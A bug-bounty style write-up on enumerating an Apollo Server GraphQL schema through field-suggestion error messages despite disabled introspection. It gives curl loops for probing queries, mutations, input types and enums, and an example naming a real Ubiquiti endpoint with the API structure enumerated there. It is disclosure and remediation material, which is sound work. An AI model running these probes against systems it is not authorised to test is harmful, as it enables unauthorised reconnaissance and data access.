# GraphQL Field-Suggestion Schema Enumeration (Apollo Server)

When Apollo Server has **introspection disabled** but **field suggestions remain enabled** (default when `NODE_ENV` ≠ `production`), attackers can enumerate the full schema by sending deliberately misspelled field names and reading "Did you mean?" error responses. This works on both queries and mutations and reveals input types, required arguments, and enum values — effectively bypassing `introspection: false`.

## Technique

### Step 1: Detect field suggestions

```bash
curl -sk -X POST 'https://target/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ usr { id } }"}'
```

If response contains `"Did you mean \"user\"?"` — suggestions are ON.

### Step 2: Enumerate Query fields

```bash
for field in user users me notifications posts topics stories questions tags; do
  curl -sk -X POST 'https://target/graphql' \
    -H 'Content-Type: application/json' \
    -d "{\"query\":\"{ ${field}z { id } }\"}" | grep "Did you mean"
done
```

### Step 3: Enumerate Mutation fields

```bash
for field in login logout register createUser updateUser deleteUser createPost createComment upvote follow; do
  curl -sk -X POST 'https://target/graphql' \
    -H 'Content-Type: application/json' \
    -d "{\"query\":\"mutation { ${field}q { __typename } }\"}" | grep "Did you mean"
done
```

### Step 4: Enumerate input type fields

Send a mutation with one fake field — errors reveal all required fields:

```bash
curl -sk -X POST 'https://target/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"mutation { login(input: { email: \"x\" }) { __typename } }"}'
```

Example error output revealing complete `LoginInput` structure:
```
Field "LoginInput.token" of required type "String!" was not provided.
Field "LoginInput.redirectUrl" of required type "String!" was not provided.
Field "LoginInput.codeVerifier" of required type "String!" was not provided.
Field "email" is not defined by type "LoginInput".
```

### Step 5: Enumerate enum values

Misspelled enum values trigger "Did you mean?" with correct values:

```bash
curl -sk -X POST 'https://target/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"mutation { upvote(input:{entityId:\"x\",entityType:Question}){__typename}}"}'
```

Response: `"Value \"Question\" does not exist in \"VoteEntityType\" enum. Did you mean the enum value \"QUESTION\"?"`

### Step 6: Data access via unauthenticated queries

Not all Query fields require auth. Try discovered fields without authentication:

```bash
curl -sk -X POST 'https://target/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ questions { items { id title } } }"}'
```

## Key Signals

- Introspection returns `"INTROSPECTION_DISABLED"` → try field suggestions
- `"Cannot query field \"X\" on type \"Type\". Did you mean \"Y\"?"` → suggestions ON
- Apollo Server 4 disables suggestions when `NODE_ENV=production` — if enabled, server may be in dev mode
- Batching errors: `"Operation batching disabled."` → good, server has CSRF protection
- Mutation-level auth returns: `"Authentication required"` with `errorCode: 401`

## Real-World Example: Ubiquiti community.svc.ui.com (May 2026)

**Target**: Ubiquiti Community GraphQL at `community.svc.ui.com` (Apache Server, no Cloudflare blocking)  
**Program**: HackerOne Ubiquiti Inc. (`ui`), scope `*.ui.com` wildcard  
**Bounty**: $100-$50K

**Enumerated Query types** (6 found):
- `userSelf` — returns null for unauthenticated (field-level auth, good)
- `stories` — returns 20 stories with titles/authors without auth
- `questions` — returns 20 questions with titles without auth
- `notifications` — requires auth
- `tags` — returns 67 product tags without auth

**Enumerated Mutation types** (11 found):
- `login` — SSO/OAuth via `LoginInput { token, redirectUrl, codeVerifier }`
- `logout`, `registerView`, `createQuestion`, `createAnswer`, `updateAnswer`, `deleteAnswer`
- `createComment`, `createStory`, `upvote`, `follow`, `unfollow`

**Enumerated Input types** (6 found):
- `LoginInput` — `{ token: String!, redirectUrl: String!, codeVerifier: String! }`
- `CreateQuestionInput` — `{ id: ID! (UUID), title: String, content: [ContentInput!]! }`
- `CreateStoryInput` — `{ id: ID!, content: [ContentInput!]!, coverImage: String!, location: LocationInput!, tags: [String!]! }`
- `VoteInput` — `{ entityId: ID!, entityType: VoteEntityType! }`
- `FollowInput` — `{ entityId: ID!, entityType: FollowEntityType! }`
- `ViewInput` — for `registerView` mutation

**Enumerated Enums**:
- `VoteEntityType` — includes `QUESTION`
- `ContentType` — values enumerable
- `FollowEntityType` — values enumerable

**Result**: Report submitted as CWE-200, Medium severity. Full remediation: `fieldSuggestions: false` in Apollo Server config.

## Reporting

- **Weakness**: CWE-200 (Information Exposure)
- **VRT (Bugcrowd)**: Sensitive Data Exposure → Disclosure of Secrets → Intentionally Public, Sample or Invalid
- **Severity**: Medium (P4) if schema reveals auth mechanism and internal input structures; Low (P5) if only query names are leaked
- **Impact highlight**: "Attacker can map complete API surface — all queries, mutations, input types, and enum values — bypassing introspection=off"
- **Remediation**: `fieldSuggestions: false` in Apollo Server, or set `NODE_ENV=production` (Apollo Server 4 disables suggestions in production by default)

## Pitfalls

- Community/support GraphQL endpoints are more likely to have suggestions enabled than main app APIs — the server config is often less strict on non-critical services
- Some mutations may pass GraphQL validation but then fail at the auth layer — this is still useful for enumeration since the error reveals the field names before auth is checked
- ID fields often expect UUID format — a non-UUID value triggers `"Expected type 'ID'"` which confirms the field exists
- SPA catch-all routing means `GET /graphql` returns HTML (the SPA) but `POST /graphql` with proper Content-Type reaches the actual GraphQL server
- Apollo Server adds `x-apollo-operation-name` header requirement for CSRF protection — always include it in requests